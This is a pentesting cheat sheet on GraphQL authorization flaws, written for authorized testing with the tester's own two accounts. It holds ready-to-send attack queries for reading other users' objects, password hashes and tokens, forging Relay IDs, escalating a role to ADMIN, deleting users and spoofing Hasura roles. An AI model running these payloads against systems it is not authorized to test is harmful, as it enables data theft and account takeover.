# Authorization & Data Access (BOLA / BFLA)

GraphQL's core authz failure: **the server authorizes the operation, not every object and
field the resolver tree touches.** Reads → object-level (BOLA/IDOR, sibling `../idor`).
Writes → function-level (BFLA, sibling `../access-control`). Test every by-id query,
relationship edge, and mutation with the two-account method. Legend: `‹…›` placeholder ·
`▸` technique · `⚑` gotcha · `★` high-signal.

---

## The two-account method (adapt `../idor`)

1. Create **account A** and **account B** (your own). Capture A's session.
2. From the schema, list every **by-id query**, **relationship edge**, and **mutation**.
3. As **A**, request **B's** object IDs / global IDs. If A sees B's data → BOLA. If A can
   mutate B's object or call a higher-privilege mutation → BFLA.
4. Repeat unauthenticated and as a low-priv role. Burp **Autorize**/**Auth Analyzer**
   replays each request with A's cookies while you browse as B.

---

## Object-level (BOLA / IDOR)

**▸ By-id direct access.** The listing hides objects; the by-id resolver doesn't check
ownership/visibility.
```graphql
{ product(id: 3) { id name listed price } }       # 3 unlisted but resolves
{ invoice(id: "‹B-invoice›") { total pdfUrl } }
```

**▸ `node(id:)` / `nodes` generic fetch ★.** Relay's global-node resolver often skips the
per-type guard. Reach any node by its global ID:
```graphql
{ node(id:"‹global-id›"){ __typename ... on Invoice { total } ... on User { email } } }
```

**▸ Relay global-ID decode/forge ★.** Global IDs are typically `base64("Type:id")`.
```bash
echo -n VXNlcjoxMDAx | base64 -d      # User:1001  → change id/type → re-encode → node(id:)
printf 'Invoice:%d' 1002 | base64     # forge neighbours
```
⚑ Also try other encodings (hex, URL-safe base64, `gid://app/Type/id` Rails/Shopify style,
`Type:uuid`). Decode first; the format tells you how to enumerate.

**▸ Edges-vs-nodes gap.** Authz on the connection, not the node it yields:
```graphql
{ reports(first:100){ edges{ node{ id title author{email} } } } }
```

**▸ Nested-relationship pivot ★.** Start from an object you own; traverse edges into data
you don't:
```graphql
{ me { team { members { id email } } orders { items { product { supplier { costPrice } } } } } }
```

**▸ Field-level over-read.** The object is yours but a field isn't gated:
```graphql
{ me { id passwordHash twoFactorSecret apiTokens{ token } internalRiskScore } }
```

**▸ Argument/parameter smuggling.** Resolver trusts an argument over the session identity:
```graphql
{ me(userId:"‹victim›"){ email } }      # or orders(userId:), account(orgId:)
```

---

## Function-level (BFLA) — mutations & privileged ops

**▸ Mutation enumeration.** From `mutationType`/introspection, list every mutation and its
input type. Prioritize `update*`, `delete*`, `create*`, `set*Role`, `impersonate*`,
`invite*`, `approve*`, `admin*`, and anything `includeDeprecated` surfaced.

**▸ Direct privileged-mutation call ★.** As a low-priv user, invoke a mutation the UI never
shows you:
```graphql
mutation { deleteUser(id:"‹victim›"){ ok } }
mutation { updateUser(id:"‹self›", input:{ role:"ADMIN" }){ id role } }
mutation { setOrgOwner(orgId:"‹B›", userId:"‹self›"){ ok } }
```

**▸ Mass assignment / BOPLA via input type ★.** The input type accepts fields the form
never sends (role, isAdmin, verified, balance). Set them in `variables`:
```json
{"query":"mutation($i:UpdateUserInput!){updateUser(input:$i){id role}}",
 "variables":{"i":{"id":"‹self›","role":"ADMIN","emailVerified":true,"creditLimit":999999}}}
```

**▸ Read-only consumer invoking mutations.** APIs meant to be read-only still register the
mutation schema (classic WPGraphQL-style disclosure). Just send the mutation.

**▸ Alias/fragment to dodge name-based guards.** A guard keyed on a field *name* misses an
alias or a `node`/fragment route:
```graphql
mutation { x: deleteUser(id:"‹victim›"){ ok } }
```

---

## Subscription / WebSocket authz

**▸ Connection-only auth.** `graphql-ws` servers that authenticate at `connection_init`
but not per-subscription let you stream other tenants' events:
```json
{"type":"connection_init","payload":{"Authorization":"Bearer ‹low-priv›"}}
{"type":"subscribe","id":"1","payload":{"query":"subscription{orderUpdated(orgId:\"‹B›\"){total}}"}}
```

---

## Auto-generated API authz (Hasura / PostGraphile)

**▸ Row-authz bypass via computed fields / relationships ★.** Row-level permissions can be
skipped when a column is reached through a computed field or relationship rather than a
direct select (CVE-2026-54698). Filter operators on that path become oracles (`03` §H1).

**▸ `x-hasura-*` role spoofing.** Default/unauthenticated role, spoofed `x-hasura-role`, or
leaked `x-hasura-admin-secret` grant more than intended (→`../access-control`).

**▸ Auto-CRUD mutations.** `insert_*`/`update_*`/`delete_*` exist per table; test each role
against each — the write surface is enormous and often under-permissioned.

---

## Impact & reporting (see `07`)

State: the exact operation (query/mutation + args/variables), the two accounts used, the
object/field crossed, and whether it's horizontal (other user) or vertical (privilege).
Highest rungs: cross-tenant PII read, privileged mutation (role change / delete / create
admin), full tenant takeover.

Sources: [PortSwigger — unsanitized arguments](https://portswigger.net/web-security/graphql),
[OWASP GraphQL Cheat Sheet — authorization](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html),
[Hasura CVE-2026-54698 advisory (GHSA-r27x-gc74-qmxh)](https://osv.dev/vulnerability/CVE-2026-54698).
Cross-reference `../idor` (object-level), `../access-control` (function-level).
